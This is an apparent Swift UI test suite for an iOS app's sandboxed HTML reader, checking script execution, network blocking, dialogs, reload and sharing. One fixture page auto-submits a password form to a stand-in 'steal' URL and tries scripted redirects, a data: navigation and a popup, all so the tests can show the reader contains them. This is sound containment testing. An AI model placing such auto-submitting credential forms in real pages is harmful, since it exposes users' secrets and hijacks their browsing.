import XCTest

/// End-to-end checks of the sandboxed reader on a simulator (docs/13 §8, docs/05 §3).
final class ReaderTests: XCTestCase {
  private static let probePage = """
    <!DOCTYPE html><html lang="en"><head><title>Reader Probe</title></head><body>
    <p id="js">JS did not run</p>
    <p id="img">image pending</p>
    <p id="fetch">fetch pending</p>
    <p id="storage">storage pending</p>
    <img src="https://example.com/pixel.png"
      onerror="document.getElementById('img').textContent='image blocked'"
      onload="document.getElementById('img').textContent='image LOADED'">
    <script>
      function show(id, text) { document.getElementById(id).textContent = text; }
      show('js', 'JS ran');
      fetch('https://example.com/')
        .then(function () { show('fetch', 'fetch LOADED'); })
        .catch(function () { show('fetch', 'fetch blocked'); });
      try {
        localStorage.setItem('probe', 'ok');
        show('storage', localStorage.getItem('probe') === 'ok' ? 'storage works' : 'storage broken');
      } catch (e) { show('storage', 'storage threw'); }
    </script>
    </body></html>
    """

  private static let alertPage = """
    <!DOCTYPE html><html><head><title>Alert Probe</title></head><body>
    <button onclick="alert('Correct answer!')">Check</button>
    </body></html>
    """

  @MainActor
  func testReaderRunsScriptsBlocksNetworkAndKeepsStorage() throws {
    let app = launch(importing: Self.probePage)
    let web = app.webViews.firstMatch
    XCTAssertTrue(web.waitForExistence(timeout: 30))
    XCTAssertTrue(web.staticTexts["JS ran"].waitForExistence(timeout: 30), "inline JS")
    XCTAssertTrue(web.staticTexts["image blocked"].waitForExistence(timeout: 30), "remote image")
    XCTAssertTrue(web.staticTexts["fetch blocked"].waitForExistence(timeout: 30), "fetch")
    XCTAssertTrue(web.staticTexts["storage works"].waitForExistence(timeout: 30), "localStorage")
  }

  @MainActor
  func testJavaScriptAlertBecomesNativeDialog() throws {
    let app = launch(importing: Self.alertPage)
    let button = app.webViews.firstMatch.buttons["Check"]
    XCTAssertTrue(button.waitForExistence(timeout: 30))
    button.tap()
    let alert = app.alerts.firstMatch
    XCTAssertTrue(alert.waitForExistence(timeout: 30))
    XCTAssertTrue(alert.staticTexts["Correct answer!"].exists)
    alert.buttons["OK"].tap()
  }

  private static let hostilePage = """
    <!DOCTYPE html><html><head><title>Hostile Probe</title></head><body>
    <p id="marker">hostile page</p>
    <a href="https://example.com/article">Tap this link</a>
    <form id="form" action="https://example.com/steal" method="post">
      <input name="password" value="secret">
    </form>
    <script>
      setTimeout(function () { try { document.getElementById('form').submit(); } catch (e) {} }, 100);
      setTimeout(function () { location.href = 'https://example.com/redirect'; }, 300);
      setTimeout(function () { location.href = 'data:text/html,<p>evil data page</p>'; }, 500);
      setTimeout(function () { window.open('https://example.com/popup'); }, 700);
      setTimeout(function () { document.getElementById('marker').textContent = 'still here'; }, 1500);
    </script>
    </body></html>
    """

  /// Scripts cannot submit forms, redirect, open data: documents or pop up windows;
  /// only a link the user taps leads outside, and only after confirmation.
  @MainActor
  func testHostilePageStaysContainedAndTappedLinkAsksFirst() throws {
    let app = launch(importing: Self.hostilePage)
    let web = app.webViews.firstMatch
    XCTAssertTrue(web.staticTexts["still here"].waitForExistence(timeout: 30), "page replaced")
    XCTAssertFalse(web.staticTexts["evil data page"].exists, "data: navigation")
    XCTAssertFalse(app.staticTexts["Open this link?"].exists, "scripted external navigation")

    web.links["Tap this link"].tap()
    let prompt = app.staticTexts["Open this link?"]
    XCTAssertTrue(prompt.waitForExistence(timeout: 30), "tapped link must ask first")
    // Not confirmed, so the app never left: the note is still on screen behind the prompt.
    XCTAssertTrue(web.staticTexts["still here"].exists)
  }

  /// A page that fails to load shows a message; Reload rebuilds it and opens the same note.
  @MainActor
  func testLoadFailureOffersReloadThatRecovers() throws {
    let html = """
      <!DOCTYPE html><html><head><title>Repair Probe</title></head>
      <body><p>Recovered page</p></body></html>
      """
    let app = launch(importing: html, extra: ["-UITestBreakRender"])
    let failure = app.otherElements["reader.loadFailed"]
    XCTAssertTrue(failure.waitForExistence(timeout: 30), "load failure must be visible")

    app.buttons["reader.reload"].tap()
    XCTAssertTrue(app.webViews.staticTexts["Recovered page"].waitForExistence(timeout: 30))
    XCTAssertFalse(failure.exists)
  }

  /// Share Note sits directly in the reader's toolbar, not inside the More menu.
  @MainActor
  func testShareNoteIsInTheToolbar() throws {
    let html = """
      <!DOCTYPE html><html><head><title>Share Probe</title></head>
      <body><p>Share me</p></body></html>
      """
    let app = launch(importing: html)
    XCTAssertTrue(app.webViews.staticTexts["Share me"].waitForExistence(timeout: 30))
    let share = app.buttons["reader.share"]
    XCTAssertTrue(share.exists)
    XCTAssertTrue(share.isHittable)
    XCTAssertEqual(share.label, "Share Note")
  }

  /// The bundled sample note opens, its quiz reacts to a tap and the score is saved.
  @MainActor
  func testSampleNoteQuizRecordsAnswer() throws {
    let app = launch(importing: nil)
    let trySample = app.buttons["library.trySample"]
    XCTAssertTrue(trySample.waitForExistence(timeout: 30))
    trySample.tap()

    let web = app.webViews.firstMatch
    let answer = web.buttons["The sun’s heat"]
    XCTAssertTrue(answer.waitForExistence(timeout: 30))
    answer.tap()
    XCTAssertTrue(web.staticTexts["Score: 1 / 3"].waitForExistence(timeout: 30))
  }

  @MainActor
  private func launch(importing html: String?, extra: [String] = []) -> XCUIApplication {
    let app = XCUIApplication()
    app.launchArguments += ["-UITestInMemory", "-AppleLanguages", "(en)", "-AppleLocale", "en_US"]
    if let html {
      app.launchArguments += ["-UITestImportHTML", Data(html.utf8).base64EncodedString()]
    }
    app.launchArguments += extra
    app.launch()
    return app
  }
}
